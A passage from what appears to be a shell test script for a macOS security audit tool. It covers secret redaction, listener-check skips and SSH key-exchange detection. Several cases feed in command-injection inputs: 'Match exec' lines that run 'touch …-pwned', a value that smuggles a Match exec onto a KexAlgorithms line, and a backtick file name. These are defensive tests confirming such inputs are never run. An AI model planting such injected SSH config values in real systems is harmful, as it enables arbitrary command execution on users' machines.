check "1.7 A14 a versioned interpreter gets the temp flag in a hook and in a server" [ "$(awk -F'\t' '($1 == "hook" && $3 == "PreCompact") || ($1 == "mcp" && $3 == "pl") {print $5 ":" $6}' "$A/rows" | paste -sd, -)" = "python3:temp,perl5.34:temp" ]
check "1.7 A osascript printed no error" [ ! -s "$A/rows.err" ]
check "1.7 A the report holds no secret" [ -z "$(cat "$E/a11/body" "$E/a11/find" | grep -E 'SECRET')" ]
check "1.7 A2 no part of a quoted or escaped environment value appears in the rows or the report" [ -z "$(cat "$A/rows" "$A/f" "$E/a11/body" "$E/a11/find" | grep -E 's3cr3tPart|secretPart2|s3cr3tSingle')" ]
check "1.7 A2 no word of a prefix shape appears in the rows or the report" [ -z "$(cat "$A/rows" "$A/f" "$E/a11/body" "$E/a11/find" | grep -E 'SECRET[a-k]')" ]
check "1.7 A2 no word inside a substitution in an environment prefix appears in the rows or the report" [ -z "$(cat "$A/rows" "$A/f" "$E/a11/body" "$E/a11/find" | grep -wE 'tok|tok2')" ]

# 1.7.1 L: a listener check that netstat cannot feed records a skip that names its finding IDs, so --compare says "not checked".
L=$T/171; mkdir -p "$L"
( SKIPS="$L/l1"; : > "$SKIPS"; netstat_gap tcp "Active Internet connections" 0 )
check "1.7.1 L1 netstat lists no TCP sockets and no privileged lsof: TCP skip with its IDs" [ "$(cut -f2,4 "$L/l1")" = $'TCP listeners (own processes only)\tMA-NETWORK-001 MA-NETWORK-002 MA-NETWORK-008 MA-NETWORK-010' ]
( SKIPS="$L/l2"; : > "$SKIPS"; netstat_gap tcp $'Active Internet connections\ntcp4 0 0 10.0.0.2.50000 17.0.0.1.443 ESTABLISHED' 0 )
check "1.7.1 L2 netstat lists TCP sockets but no listener: no TCP skip" [ ! -s "$L/l2" ]
( SKIPS="$L/l3"; : > "$SKIPS"; netstat_gap tcp "" 1 )
check "1.7.1 L3 privileged lsof ran: no TCP skip" [ ! -s "$L/l3" ]
( SKIPS="$L/l4"; : > "$SKIPS"; netstat_gap tftp "Active Internet connections" )
check "1.7.1 L4 netstat lists no UDP sockets: TFTP skip with MA-SHARING-001" [ "$(cut -f2,4 "$L/l4")" = $'TFTP listener\tMA-SHARING-001' ]
( SKIPS="$L/l5"; : > "$SKIPS"; netstat_gap tftp $'Active Internet connections\nudp4 0 0 *.5353 *.*' )
check "1.7.1 L5 netstat lists UDP sockets: no TFTP skip" [ ! -s "$L/l5" ]
check "1.7.1 L6 the UDP lsof skip names its IDs" [ "$(skip_row "lsof UDP listeners")" = "MA-NETWORK-008 MA-NETWORK-009 MA-NETWORK-010" ]
check "1.7.1 L7 the TCP lsof skip, recorded on every run without the rules, names no IDs" [ -z "$(skip_row "lsof listeners")" ]
cat > "$L/old.json" <<'EOF'
{"schema": "macassay-report/1", "host": "mini", "date": "2026-12-03 09:00 PST", "options": {},
 "findings": [{"id": "MA-NETWORK-002", "severity": "INFO", "section": "Network", "text": "root listener"},
              {"id": "MA-BACKUPS-001", "severity": "MEDIUM", "section": "Backups", "text": "fixed"}]}
EOF
mkfix "$L/c"; ( SKIPS="$L/c/skipped.tsv"; netstat_gap tcp "" 0 )
( TMP="$L/c.tmp"; mkdir -p "$TMP"; compare_load "$L/old.json"; FMTS="json"; OUT="$L/cbase"; DEFBASE=x
  STDOUT=0; FAILON=""; COMPARE="$L/old.json"; render_all "$L/c" 2>/dev/null )
check "1.7.1 L8 a vanished root listener finding is not checked" grep -q $'^not_checked\tMA-NETWORK-002\t' "$L/c.tmp/render/changes.tsv"
check "1.7.1 L8 a vanished finding of another check is still resolved" grep -q $'^resolved\tMA-BACKUPS-001\t' "$L/c.tmp/render/changes.tsv"

# 1.8 K: SSH key exchange (dev/features/ssh-kex-1.8-tests.md). Fixtures live in $X; check names start with "1.8 ".
# The cases that compute a list run /usr/bin/ssh -G, which makes no connection, so they depend on the installed OpenSSH.
X="$T/v18"; mkdir -p "$X/sys/ssh_config.d" "$X/sys/crypto" "$X/nokex"
printf 'Include %s/sys/ssh_config.d/*\n' "$X" > "$X/sys/ssh_config"
printf 'Host *\n  SendEnv LANG LC_*\n  Include %s/sys/crypto.conf\n' "$X" > "$X/sys/ssh_config.d/100-macos.conf"
printf 'KexAlgorithms ^ecdh-sha2-nistp256\n' > "$X/sys/crypto/apple.conf"
ln -s crypto/apple.conf "$X/sys/crypto.conf"
printf 'Host *\n  SendEnv LANG LC_*\n' > "$X/nokex/ssh_config"
# kx NAME [SYSCONFIG]: reads $X/NAME/home/.ssh/config and the system config (default: Apple's chain) with ssh_cfg, as section 11
# does, then runs kex_client_report with fresh BODY, FIND, and SKIPS under $X/NAME.
kx() { local d="$X/$1" sys="${2:-$X/sys/ssh_config}"; mkdir -p "$d/home/.ssh"; : > "$d/body"; : > "$d/find"; : > "$d/skips"
  printf 'Include %s\nInclude %s\n' "$d/home/.ssh/config" "$sys" > "$d/top"
  ( THOME="$d/home"; SSH_SEEN=""; BODY="$d/body"; FIND="$d/find"; SKIPS="$d/skips"; SECT_N=11
    { ssh_cfg "$d/home/.ssh/config" 1 all; ssh_cfg "$sys" 1 all; } > "$d/sshc"; kex_client_report "$d/sshc" ); }
# oracle NAME [HOST]: the list from kex_general and kex_list equals the list from /usr/bin/ssh -G on the same files.
oracle() { local d="$X/$1" g want got
  want=$(/usr/bin/ssh -F "$d/top" -G "${2:-x}" </dev/null 2>/dev/null | awk 'tolower($1) == "kexalgorithms" {print $2}')
  if g=$(kex_general "$d/sshc"); then got=$(kex_list "${g%%$'\t'*}"); else got=$(kex_list); fi
  [ -n "$want" ] && [ "$got" = "$want" ]; }
kcfg() { mkdir -p "$X/$1/home/.ssh"; cat > "$X/$1/home/.ssh/config"; }

check "1.8 K1 mlkem first is a hybrid" [ "$(kex_first mlkem768x25519-sha256,curve25519-sha256)" = $'mlkem768x25519-sha256\thybrid' ]
check "1.8 K2 sntrup first is a hybrid" [ "$(kex_first sntrup761x25519-sha512@openssh.com,ecdh-sha2-nistp256)" = $'sntrup761x25519-sha512@openssh.com\thybrid' ]
check "1.8 K3 mlkem768nistp256 is a hybrid" [ "$(kex_first mlkem768nistp256-sha256)" = $'mlkem768nistp256-sha256\thybrid' ]
check "1.8 K4 Apple's order is classical first" [ "$(kex_first ecdh-sha2-nistp256,mlkem768x25519-sha256)" = $'ecdh-sha2-nistp256\tclassical' ]
check "1.8 K5 FIPS list is classical" [ "$(kex_first ecdh-sha2-nistp256)" = $'ecdh-sha2-nistp256\tclassical' ]
check "1.8 K6 an empty list fails" not kex_first ""

kcfg c1 <<'EOF'
KexAlgorithms ^mlkem768x25519-sha256
EOF
kx c1
check "1.8 C1 a top-level user value wins over Apple's: no finding" [ ! -s "$X/c1/find" ]
check "1.8 C1 source is ~/.ssh/config" has "$X/c1/body" "mlkem768x25519-sha256 first (hybrid), set by ~/.ssh/config"
kx c2
check "1.8 C2/C14 Apple's chain gives MA-CREDENTIALS-011 HIGH" grep -q $'^HIGH\tMA-CREDENTIALS-011\t' "$X/c2/find"
check "1.8 C2/C14 the finding names the client, the method, and the file" has "$X/c2/find" "/usr/bin/ssh uses a classical key exchange first (ecdh-sha2-nistp256, set by $X/sys/crypto.conf)"
kcfg c3 <<'EOF'
Host example.com
  KexAlgorithms ^mlkem768x25519-sha256
EOF
kx c3
check "1.8 C3 a named-host value is counted" has "$X/c3/body" "KexAlgorithms lines in Host or Match blocks: 1"
check "1.8 C3 a named-host value is not the general value" grep -q $'\tMA-CREDENTIALS-011\t' "$X/c3/find"
kcfg c4 <<'EOF'
Host example.com
  User u
Host *
  KexAlgorithms ^mlkem768x25519-sha256
EOF
kx c4
check "1.8 C4 a value under Host * is the general value" [ ! -s "$X/c4/find" ]
kcfg c5 <<'EOF'
Match host example.com
  KexAlgorithms ^mlkem768x25519-sha256
EOF
kx c5
check "1.8 C5 a value under Match host is counted, not general" [ "$(grep -c 'KexAlgorithms lines in Host or Match blocks: 1' "$X/c5/body")$(grep -c MA-CREDENTIALS-011 "$X/c5/find")" = 11 ]
kx c6 "$X/nokex/ssh_config"
check "1.8 C6 no value anywhere: compiled default, no finding" [ ! -s "$X/c6/find" ]
check "1.8 C6 source is the compiled default" has "$X/c6/body" "set by compiled default"
mkdir -p "$X/c7/home/.ssh"; printf 'KexAlgorithms ^mlkem768x25519-sha256\n' > "$X/c7/home/.ssh/extra.conf"
printf 'Include %s\n' "$X/c7/home/.ssh/extra.conf" | kcfg c7
kx c7
check "1.8 C7 an included user file sets the value, shown under ~" has "$X/c7/body" "set by ~/.ssh/extra.conf"
check "1.8 C7 no finding" [ ! -s "$X/c7/find" ]
printf 'Match exec "touch %s/c8-pwned"\n  KexAlgorithms ^mlkem768x25519-sha256\n' "$X" | kcfg c8
kx c8
check "1.8 C8 Match exec is never run" [ ! -e "$X/c8-pwned" ]
check "1.8 C8 a value under Match exec is counted, not general" [ "$(grep -c 'KexAlgorithms lines in Host or Match blocks: 1' "$X/c8/body")$(grep -c MA-CREDENTIALS-011 "$X/c8/find")" = 11 ]
printf 'KexAlgorithms curve25519-sha256 Match exec "touch %s/c9-pwned"\n' "$X" | kcfg c9
kx c9
check "1.8 C9 an injected value is refused and never run" [ ! -e "$X/c9-pwned" ]
check "1.8 C9 skip with MA-CREDENTIALS-011, no finding" [ "$(cut -f2,4 "$X/c9/skips")$(wc -l < "$X/c9/find" | tr -d ' ')" = $'SSH client key exchange\tMA-CREDENTIALS-0110' ]
printf 'KexAlgorithms bogus-kex\n' | kcfg c10
kx c10
check "1.8 C10 an unknown method gives a skip, no finding" [ "$(cut -f2,4 "$X/c10/skips")$(wc -l < "$X/c10/find" | tr -d ' ')" = $'SSH client key exchange\tMA-CREDENTIALS-0110' ]
printf 'KexAlgorithms -mlkem*,sntrup*\n' | kcfg c11
kx c11
check "1.8 C11 removing the hybrids gives the finding" grep -q $'\tMA-CREDENTIALS-011\t' "$X/c11/find"
printf 'KexAlgorithms -*\n' | kcfg k6
kx k6
check "1.8 K6 an empty effective list gives the skip" [ "$(cut -f2,4 "$X/k6/skips")" = $'SSH client key exchange\tMA-CREDENTIALS-011' ]
mkdir -p "$X/c12/inc"; printf 'KexAlgorithms ^ecdh-sha2-nistp256\n' > "$X/c12/inc/a\`b[x](y).conf"
printf 'Include %s/c12/inc/*\n' "$X" | kcfg c12
kx c12
check "1.8 C12 the file name is escaped in the evidence" has "$X/c12/body" 'ab\[x\](y).conf'
check "1.8 C12 no backtick reaches the finding" hasnt "$X/c12/find" '`'
mkdir -p "$X/c13/inc"
printf 'KexAlgorithms ^ecdh-sha2-nistp256\n' > "$X/c13/inc/100-x.conf"
printf 'KexAlgorithms ^mlkem768x25519-sha256\n' > "$X/c13/inc/050-pq.conf"
printf 'KexAlgorithms ^curve25519-sha256\n' > "$X/c13/inc/200-y.conf"
printf 'Include %s/c13/inc/*.conf\n' "$X" | kcfg c13
kx c13
check "1.8 C13 glob matches are read in byte order" has "$X/c13/body" "050-pq.conf"
check "1.8 C13 no finding" [ ! -s "$X/c13/find" ]
printf 'KexAlgorithms +diffie-hellman-group1-sha1\n' | kcfg c15
kx c15
check "1.8 C15 a general + value keeps the hybrid first" [ ! -s "$X/c15/find" ]
mkdir -p "$X/c16"; printf 'Host a.example\n  User u\nHost b.example\n  User v\n' > "$X/c16/hosts.conf"
printf 'Include %s/c16/hosts.conf\nKexAlgorithms ^mlkem768x25519-sha256\n' "$X" | kcfg c16
kx c16
mkdir -p "$X/c17"; printf 'Host *\n  KexAlgorithms ^mlkem768x25519-sha256\n' > "$X/c17/star.conf"
printf 'Host example.com\n  Include %s/c17/star.conf\n' "$X" | kcfg c17
kx c17
check "1.8 C17 Host * inside an Include under a named host stays specific" grep -q $'\tMA-CREDENTIALS-011\t' "$X/c17/find"
mkdir -p "$X/c18/inc"; printf 'KexAlgorithms ^ecdh-sha2-nistp256\n' > "$X/c18/inc/x"$'\t''^mlkem768x25519-sha256 #.conf'
printf 'Include %s/c18/inc/*\n' "$X" | kcfg c18
kx c18
check "1.8 C18 a tab in a file name does not change the value" grep -q $'\tMA-CREDENTIALS-011\t' "$X/c18/find"
kcfg c19 <<'EOF'
Host old
  KexAlgorithms +diffie-hellman-group1-sha1
Host *
  KexAlgorithms ^mlkem768x25519-sha256,sntrup761x25519-sha512@openssh.com
EOF
kx c19
check "1.8 C19 the guidance block gives no finding" [ ! -s "$X/c19/find" ]
check "1.8 C19 a legacy Host block above it keeps its value" [ -n "$(/usr/bin/ssh -F "$X/c19/top" -G old </dev/null 2>/dev/null | grep -i '^kexalgorithms .*diffie-hellman-group1-sha1')" ]
kcfg r1 <<'EOF'
Host * # every host
  KexAlgorithms ^mlkem768x25519-sha256
EOF
kx r1
check "1.8 R1 a comment on the Host * line keeps it for every host" [ ! -s "$X/r1/find" ]
printf 'KexAlgorithms ^ecdh-sha2-nistp384\377\n' | kcfg r2
( LC_ALL=en_US.UTF-8; kx r2 ) 2> "$X/r2.err"
check "1.8 R2 an invalid byte in the value gives the skip under a UTF-8 locale, as ssh refuses it" [ "$(cut -f2 "$X/r2/skips")$(wc -l < "$X/r2/find" | tr -d ' ')" = "SSH client key exchange0" ]
printf 'Host legacy\n  Include %s/sys/crypto.conf\n' "$X" | kcfg r3
kx r3
check "1.8 R3 a system file included under a named host is still read for every host" grep -q $'\tMA-CREDENTIALS-011\t' "$X/r3/find"
for c in c1 c2 c3 c4 c5 c7 c11 c12 c13 c15 c16 c17 c18 c19 r1 r3; do check "1.8 O1 $c list equals ssh -G" oracle "$c"; done

printf 'port 22\nkexalgorithms ecdh-sha2-nistp256,mlkem768x25519-sha256,sntrup761x25519-sha512\n' > "$X/s1"
printf 'port 22\nkexalgorithms ecdh-sha2-nistp256\n' > "$X/s2"
printf 'port 22\nkexalgorithms curve25519-sha256,sntrup761x25519-sha512\n' > "$X/s3"
for s in s1 s2 s3; do : > "$X/$s.find"; ( FIND="$X/$s.find"; SECT_N=6; sshd_kex_report "$X/$s" ); done
check "1.8 S1 stock sshd: no finding" [ ! -s "$X/s1.find" ]
check "1.8 S2 sshd without a hybrid: MA-SHARING-028 HIGH" grep -q $'^HIGH\tMA-SHARING-028\t' "$X/s2.find"
check "1.8 S3 a hybrid anywhere in the list: no finding" [ ! -s "$X/s3.find" ]
check "1.8 S4 the sshd skip names MA-SHARING-028" grep -qw MA-SHARING-028 <<< "$(skip_row "Effective sshd settings")"

echo ""
if [ "$FAILS" -eq 0 ]; then echo "All cases passed."; else echo "$FAILS case(s) failed."; exit 1; fi
